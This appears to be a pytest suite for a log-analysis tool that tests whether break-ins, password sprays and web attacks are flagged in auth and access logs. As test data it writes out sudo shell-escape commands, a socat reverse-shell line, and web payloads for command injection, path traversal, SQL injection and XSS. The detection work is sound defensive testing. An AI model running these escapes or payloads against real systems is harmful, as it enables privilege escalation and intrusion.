"""v1.14.0: a break-in has to show in a real server's log, not only in a small one."""
from __future__ import annotations

import socket
import threading
import time

import anthropic
import pytest

import apiclient
from tools import loganalysis as la

H = "Dec 17 02:00:00 web01 "


def auth(tmp_path, lines):
    (tmp_path / "auth.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    return la.auth_summary(str(tmp_path), "auth.log")["stdout"]


def web(tmp_path, lines):
    (tmp_path / "access.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    return la.web_log_summary(str(tmp_path), "access.log")["stdout"]


def sudo(cmd, user="eve"):
    return f"{H}sudo:   {user} : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND={cmd}"


def hit(ip, path, status=200, method="GET"):
    return f'{ip} - - [17/Dec/2026:02:00:00 +0000] "{method} {path} HTTP/1.1" {status} 10 "-" "Mozilla/5.0"'


def alerts(cmd):
    p = la._Privilege()
    p.read("sudo", sudo(cmd).split("sudo: ", 1)[1].strip())
    return list(p.alerts)


NOISE = ([f"{H}sshd[1]: Failed password for invalid user u{i} from 45.{i % 250}.{i // 250}.9 port 1 ssh2" for i in range(3000)]
         + [f"{H}sshd[1]: Accepted publickey for alice from 10.0.0.5 port {i} ssh2: ED25519 SHA256:x" for i in range(1500)]
         + [sudo(f"/usr/bin/systemctl restart svc{i}", "alice") for i in range(700)])
BREAK_IN = [f"{H}sshd[1]: Failed password for {u} from 91.2.3.4 port 1 ssh2" for u in ("bob", "carol", "dave")] + [
    f"{H}sshd[1]: Accepted password for alice from 91.2.3.4 port 1 ssh2",
    f"{H}useradd[9]: new user: name=ghost, UID=0, GID=0, home=/root, shell=/bin/bash",
    f"{H}crontab[3]: (root) REPLACE (root)", sudo("/usr/bin/systemctl stop auditd", "alice")]


def test_the_break_in_is_not_buried(tmp_path):
    """It came after every probed name and every login, and the output was full long before."""
    out = auth(tmp_path, NOISE + BREAK_IN + NOISE)
    top = out[:2500]
    assert "PASSWORD SPRAY THAT WORKED" in top and "91.2.3.4: failed on 3 other account(s), then logged in as alice" in top
    assert "ghost" in top and "root changed the crontab of root" in top and "TAMPERED WITH: alice ran" in top
    assert f"[line {len(NOISE) + 5}, Dec 17 02:00:00]" in top
    assert "alice via password from 91.2.3.4  <-- rare: 1 of 3001 logins" in out
    assert len(out) < 8000 and "CUT HERE" not in out


def test_filling_the_log_on_purpose_hides_nothing(tmp_path):
    out = auth(tmp_path, [sudo(f"/bin/bash -c {i}") for i in range(6000)] + BREAK_IN)
    assert "ghost" in out and "crontab of root" in out and "stop auditd" in out and "were not kept" in out


def test_one_account_attacked_from_everywhere(tmp_path):
    lines = [f"{H}sshd[1]: Failed password for carol from 9.9.{i}.1 port 1 ssh2" for i in range(20)]
    out = auth(tmp_path, lines + [f"{H}sshd[1]: Accepted password for carol from 9.8.7.6 port 1 ssh2"])
    assert "carol: 20 failures from 20 other addresses, then a password login from 9.8.7.6" in out
    out = auth(tmp_path, lines + [f"{H}sshd[1]: Accepted publickey for carol from 9.8.7.6 port 1 ssh2"])
    assert "FROM MANY ADDRESSES" not in out          # a key can't be guessed that way


@pytest.mark.parametrize("cmd", [
    "/usr/bin/vim -c :!/bin/sh /etc/hosts", "/usr/bin/find . -exec /bin/sh ; -quit", "/usr/bin/awk BEGIN {system(\"/bin/sh\")}",
    "/usr/bin/apt-get update -o APT::Update::Pre-Invoke::=/bin/sh", "/usr/bin/tar cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "/usr/bin/python3 -c import os; os.system(\"/bin/sh\")", "/usr/bin/docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "/usr/bin/socat TCP:10.0.0.1:443 EXEC:/bin/bash", "/usr/bin/env /bin/bash", "/usr/bin/choom -n 0 /bin/sh"])
def test_a_shell_through_any_program(cmd):
    assert any("root shell through another program" in a for a in alerts(cmd))


@pytest.mark.parametrize("cmd", [
    "/usr/bin/apt install -y zsh fish bash-completion", "/usr/bin/tail -f /var/log/syslog", "/usr/bin/vim /etc/nginx/nginx.conf",
    "/usr/sbin/usermod -s /bin/bash alice", "/usr/bin/chmod 755 /usr/local/bin/deploy.sh", "/opt/backup/backup.sh", "/usr/bin/man bash",
    "/usr/bin/docker run -v /srv/data:/data app", "/usr/bin/python3 manage.py migrate", "/usr/bin/mkdir -p /var/log/app",
    "/usr/bin/systemctl stop nginx", "/usr/bin/find /tmp -mtime +7 -delete", "/usr/bin/git pull", "/usr/bin/grep sshd /var/log/auth.log",
    "/usr/bin/mv /tmp/new.conf /etc/nginx/"])
def test_an_administrators_day_is_quiet(cmd):
    assert alerts(cmd) == []


def test_a_program_that_hides_a_shell_is_named(tmp_path):
    out = auth(tmp_path, [sudo("/usr/bin/less /etc/hosts")])
    assert "able to open a shell from the inside" in out and "eve: less (1)" in out


def test_a_log_with_only_pam_failures(tmp_path):
    out = auth(tmp_path, ["Jun 14 15:16:01 combo sshd(pam_unix)[19939]: authentication failure; logname= uid=0 euid=0 tty=NODEVssh "
                          "ruser= rhost=218.188.2.4 ", "Jun 15 02:04:59 combo sshd(pam_unix)[20882]: authentication failure; logname= "
                          "uid=0 euid=0 tty=NODEVssh ruser= rhost=220.135.151.1  user=root"])
    assert "NOT AN AUTH LOG" not in out and "Total failed logins: 2 from 2" in out and "root: 1" in out


ATTACKS = [("/x?c=id", 0), ("/x?a=1;cat+/etc/passwd", 0), ("/x?q=$(whoami)", 0), ("/uploads/a.phtml", 1), ("/uploads/a.php.png?x=1", 1),
           ("/d?f=....//....//etc/passwd", 2), ("/d?f=%25252e%25252e%25252fx", 2), ("/d?f=/var/log/apache2/access.log", 2),
           ("/d?f=php://filter/x", 2), ("/p?id=1+union+all+select+1,2", 3), ("/p?id=1'+or+'1'='1", 3), ("/p?id=1;select+pg_sleep(5)", 3),
           ("/s?q=%3Csvg/onload=alert(1)%3E", 4), ("/s?q={{7*7}}", 4)]
ORDINARY = ["/search?q=rock+and+roll", "/search?q=select+a+gift+from+us", "/search?q=O'Reilly+or+similar", "/login?next=/home/profile",
            "/a?type=id", "/q?s=ping+pong", "/a?ref=mail--", "/files/report..final.pdf", "/p?price=1..5", "/a?t=%23hashtag",
            "/wp-content/uploads/2026/12/cat.jpg", "/q?s=union+station+hotels", "/a?redirect=https://shop.example/cart"]


@pytest.mark.parametrize("path,sign", ATTACKS)
def test_what_a_request_is_trying(path, sign):
    assert la._web_sign("GET", path, la._decoded(path), "200", "") == sign


@pytest.mark.parametrize("path", ORDINARY)
def test_ordinary_requests_are_not_attacks(path):
    assert la._web_sign("GET", path, la._decoded(path), "200", "") is None


def test_the_attack_comes_before_the_bots(tmp_path):
    bots = [hit(f"60.{i % 200}.{i // 200}.3", "/wp-login.php", 404) for i in range(4000)]
    odd = [hit(f"61.{i % 200}.{i // 200}.3", f"/{chr(97 + i % 26)}{chr(97 + i // 26 % 26)}/.env", 404) for i in range(600)]
    real = [hit("91.2.3.4", f"/old{i}", 404) for i in range(9)] + [hit("91.2.3.4", "/uploads/shell.php?z=id")]
    out = web(tmp_path, bots + odd + real)
    first = out.split("FOLLOW FIRST", 1)[1].splitlines()[1]
    assert first.strip().startswith("91.2.3.4: command execution (answered 2xx)") and "9 not found" in first
    assert "(x4000 from 1000 or more addresses)" in out and len(out) < 6000


def test_patterns_are_quick_on_the_longest_line():
    for unit in ("..", "' or ", "union/**/", "<a on", "${", "/uploads/", "?a=/", "select ", "=", "--"):
        began = time.monotonic()
        la._web_sign("GET", (unit * 8192)[:8192], (unit * 8192)[:8192], "200", "")
        assert time.monotonic() - began < 2, unit


def test_a_silent_api_is_given_up_on(monkeypatch):
    """A connection that opened and never answered held a session for over an hour."""
    s = socket.create_server(("127.0.0.1", 0))
    calls = []

    def hold():
        while True:
            try:
                calls.append(s.accept()[0])
            except OSError:
                return
    threading.Thread(target=hold, daemon=True).start()
    monkeypatch.setenv("NO_PROXY", "*")
    assert apiclient.CLIENT["timeout"] <= 300 and apiclient.CLIENT["max_retries"] == 0
    c = anthropic.Anthropic(api_key="x", base_url=f"http://127.0.0.1:{s.getsockname()[1]}", **{**apiclient.CLIENT, "timeout": 0.5})
    told = []
    with pytest.raises(anthropic.APITimeoutError):
        apiclient.call_with_retry(lambda: c.messages.create(model="m", max_tokens=1, messages=[{"role": "user", "content": "x"}]),
                                  max_attempts=2, base_delay=0, on_retry=lambda *a: told.append(a))
    s.close()
    assert len(calls) == 2 and len(told) == 1
